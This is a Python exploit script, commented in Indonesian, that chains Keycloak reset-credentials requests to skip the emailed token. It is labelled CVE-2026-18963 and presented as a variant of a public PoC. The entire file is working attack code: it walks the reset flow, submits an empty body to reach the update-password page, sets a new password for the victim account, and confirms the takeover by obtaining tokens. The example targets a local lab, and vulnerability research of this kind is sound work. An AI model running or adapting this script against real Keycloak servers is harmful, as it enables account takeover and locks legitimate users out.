#!/usr/bin/env python3
"""Chain reset-credentials Keycloak tanpa token email (CVE-2026-18963 / EDB 52699).

Perbedaan dari PoC EDB: langkah "username" TIDAK membawa authenticationExecution
dari layar selector. Kalau dibawa, Keycloak 26.6.2 membuang username
(username_missing) dan rantai berhenti.

Pemakaian:
  python3 chain.py --base https://127.0.0.1:8889 --realm lab \
      --client account-console --user victim@lab.local --new-password 'Pwned!2026#lab'

Keluaran: status tiap langkah + halaman update-password + hasil login password baru.
"""
import argparse
import html
import re
import ssl
import urllib.error
import urllib.parse
import urllib.request
import http.cookiejar


def build(base, insecure):
    ctx = ssl._create_unverified_context() if insecure else ssl.create_default_context()
    jar = http.cookiejar.CookieJar()
    op = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(jar),
                                     urllib.request.HTTPSHandler(context=ctx))

    class NoRedirect(urllib.request.HTTPRedirectHandler):
        def redirect_request(self, *a, **k):
            return None

    op.add_handler(NoRedirect())
    return op, ctx


def fetch(op, url, data=None):
    body = urllib.parse.urlencode(data).encode() if data is not None else None
    req = urllib.request.Request(url, data=body,
                                 method="POST" if data is not None else "GET")
    if data is not None:
        req.add_header("Content-Type", "application/x-www-form-urlencoded")
    try:
        r = op.open(req, timeout=20)
        return r.status, r.headers.get("Location"), r.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.headers.get("Location"), e.read().decode("utf-8", "replace")


def action_of(page):
    m = re.search(r'<form[^>]*action="([^"]*)"', page)
    return html.unescape(m.group(1)) if m else None


def text(page):
    page = re.sub(r"<script.*?</script>", "", page, flags=re.S)
    return " ".join(re.sub(r"<[^>]+>", " ", page).split())


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--base", required=True)
    ap.add_argument("--realm", required=True)
    ap.add_argument("--client", default="account-console")
    ap.add_argument("--user", required=True, help="username atau email korban")
    ap.add_argument("--new-password", default=None)
    ap.add_argument("--old-password", default=None)
    ap.add_argument("--token-client", default="lab-cli")
    ap.add_argument("--insecure", action="store_true")
    a = ap.parse_args()
    base = a.base.rstrip("/")
    op, ctx = build(base, a.insecure)

    q = urllib.parse.urlencode({
        "client_id": a.client,
        "redirect_uri": f"{base}/realms/{a.realm}/account/",
        "response_type": "code", "scope": "openid", "state": "x",
        "code_challenge": "abcdefghijklmnopqrstuvwxyz1234567890ABCDEFG",
        "code_challenge_method": "S256"})
    st, _, page = fetch(op, f"{base}/realms/{a.realm}/protocol/openid-connect/auth?{q}")
    m = re.search(r'href="([^"]*login-actions/reset-credentials[^"]*)"', page)
    if not m:
        raise SystemExit("reset link tidak ada (password recovery mati?)")
    reset = urllib.parse.urljoin(base, html.unescape(m.group(1)))
    print(f"[1] authorization + link reset        {st}")

    st, _, page = fetch(op, reset)
    print(f"[2] halaman reset (form username)     {st}")

    st, _, page = fetch(op, action_of(page), {"tryAnotherWay": "on"})
    print(f"[3] POST tryAnotherWay=on (tulis note) {st} | selector: {'authenticationExecution' in page}")

    # KUNCI: hanya username, tanpa authenticationExecution
    st, _, page = fetch(op, action_of(page), {"username": a.user})
    print(f"[4] POST username saja                {st} | mail terkirim: {'receive an email' in page}")

    st, _, page = fetch(op, reset)
    print(f"[5] re-entry reset (note basi)        {st} | selector email: {'reset-credential-email' in page}")

    st, loc, page = fetch(op, action_of(page), "")
    print(f"[6] POST body KOSONG                  {st} | halaman: {text(page)[-70:]}")
    if "password" not in page.lower():
        raise SystemExit("tidak sampai ke Update password - build ini kemungkinan sudah ditambal")

    names = [n for n in re.findall(r'<input[^>]*name="([^"]*)"', page) if "password" in n]
    print(f"    field password: {names}")
    if a.new_password:
        st, loc, page = fetch(op, action_of(page), {n: a.new_password for n in names})
        print(f"[7] POST password baru                {st} | Location: {(loc or text(page)[-50:])[:80]}")

        data = urllib.parse.urlencode({"grant_type": "password", "client_id": a.token_client,
                                       "username": a.user, "password": a.new_password}).encode()
        try:
            with urllib.request.urlopen(urllib.request.Request(
                    f"{base}/realms/{a.realm}/protocol/openid-connect/token", data=data),
                    timeout=20, context=ctx) as r:
                print(f"[8] login password BARU               {r.status} (ambil token sukses)")
        except urllib.error.HTTPError as e:
            print(f"[8] login password BARU               {e.code} (cek client direct grant)")

    if a.old_password:
        data = urllib.parse.urlencode({"grant_type": "password", "client_id": a.token_client,
                                       "username": a.user, "password": a.old_password}).encode()
        try:
            with urllib.request.urlopen(urllib.request.Request(
                    f"{base}/realms/{a.realm}/protocol/openid-connect/token", data=data),
                    timeout=20, context=ctx) as r:
                print(f"[9] login password LAMA               {r.status} (masih jalan?)")
        except urllib.error.HTTPError as e:
            print(f"[9] login password LAMA               {e.code} invalid_grant (terkunci)")


if __name__ == "__main__":
    main()
